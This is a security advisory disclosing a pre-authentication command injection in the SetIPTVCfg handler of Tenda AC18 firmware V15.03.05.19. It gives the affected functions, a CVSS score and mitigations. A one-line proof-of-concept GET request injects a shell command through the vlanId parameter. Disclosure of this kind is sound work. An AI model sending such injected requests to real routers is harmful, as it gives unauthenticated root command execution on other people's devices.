# Tenda AC18 — Pre-Authentication Command Injection in `SetIPTVCfg` (`list` / `vlanId`)

| Field | Value |
|---|---|
| **Product** | Tenda AC18 (AC1900 wireless router) |
| **Firmware** | V15.03.05.19(6318) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-78 — Improper Neutralization of Special Elements used in an OS Command |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function (pre-auth `/goform/<handler>/x.jpg`) |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.8 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Command injection into `nvram set ... "<value>"` executed by root httpd |
| **Status** | Confirmed at the sink (fixture: vendor httpd, `doSystemCmd` intercepted to log format + argument) |
| **CVE ID** | *Prepared — VulDB submission blocked by rate limit (2026-12-01/02)* |
| **Disclosure** | Public advisory (this repository) |

> **Fixture note.** The vendor `httpd` runs under `qemu-arm-static`. `doSystemCmd`
> (libcommon `0x45ac`, which does `vsnprintf` then `system()`) is intercepted by a
> GOT shim that logs the format string and its arguments; execution of the formatted
> command is not performed by the shim. The request therefore proves the attacker
> string reaches the shell-command formatter, not that the shell ran.
>
> **Prior art.** CVE-2025-5606 covers AC18 **15.03.05.05** and CVE-2025-57296 covers
> AC6 **15.03.05.19** for the same handler; no exact entry for AC18 15.03.05.19 was
> found. Duplicate/merge risk is acknowledged.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/setiptvcfg_injection.py` | Sends the pre-auth request |
| `evidence/terminal-setiptvcfg.png` | Terminal capture of the intercepted sink call |

---

## 1. Summary

`/goform/SetIPTVCfg/x.jpg` is reachable without a session cookie. `formSetIptv`
(`0xb032c`) reads `stbEn`, `list`, `vlanId` and `iptvType` with `websGetVar` and calls
`sub_aff54` (`0xaff54`) when `stbEn` has length 1. That helper builds:

```
nvram set adv.iptv.stballvlans="%s"     (list)
nvram set adv.iptv.stbpvid="%s"         (vlanId)
```

and passes them to `doSystemCmd`, which formats with `vsnprintf` and calls `system()`.
Neither value is validated or escaped.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formSetIptv` (`0xb032c`) → `sub_aff54` (`0xaff54`) |
| Sink | `doSystemCmd` (`libcommon 0x45ac`) → `system()` |
| Format strings | `nvram set adv.iptv.stballvlans="%s"`, `nvram set adv.iptv.stbpvid="%s"` |

## 3. Proof of concept

```
GET /goform/SetIPTVCfg/x.jpg?stbEn=1&list=abc&vlanId=";touch /tmp/ac18-iptv;"&iptvType=1
```

Intercepted `doSystemCmd` calls (format | argument):

```
nvram set adv.iptv.stballvlans="%s"|abc|
nvram set adv.iptv.stbpvid="%s"|";touch /tmp/ac18-iptv;"|
```

On the real device the formatted string becomes
`nvram set adv.iptv.stbpvid="";touch /tmp/ac18-iptv;""` and `/bin/sh -c` executes the
injected `touch`.

## 4. Impact

- Unauthenticated command injection in the root httpd context.
- Read files, change configuration, start/stop services.
- Execution of the formatted command was not performed by the fixture shim.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: validate `list`/`vlanId` (digits/commas only), escape the shell
  quoting, and require authentication for `SetIPTVCfg`.

## 6. Evidence and limitations

- Dynamic: `doSystemCmd` interception shows the attacker string as the `%s` argument
  of the `nvram set` command; HTTP 200.
- The shim logs but does not execute; the `system()` hop is the analysed library
  behaviour, not re-executed.
- Not exercised: physical hardware, WAN-side reachability.

## 7. Timeline

- 2026-12-02 — reproduced at the sink; advisory prepared.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-setiptvcfg.png)

*Figure 1 — `doSystemCmd` interception: the attacker string is the `%s` argument of the `nvram set` command.*

![Figure 2](evidence/vendor-01-product-page.png)

*Figure 2 — Tenda official page (Tenda官网-AC18产品页-型号AC18).*

![Figure 3](evidence/vendor-02-download-center.png)

*Figure 3 — Tenda official page (Tenda官网-下载中心-搜索AC18-版本V15).*

![Figure 4](evidence/vendor-03-firmware-detail.png)

*Figure 4 — Tenda official page (Tenda官网-AC18下载详情页-版本V15).*

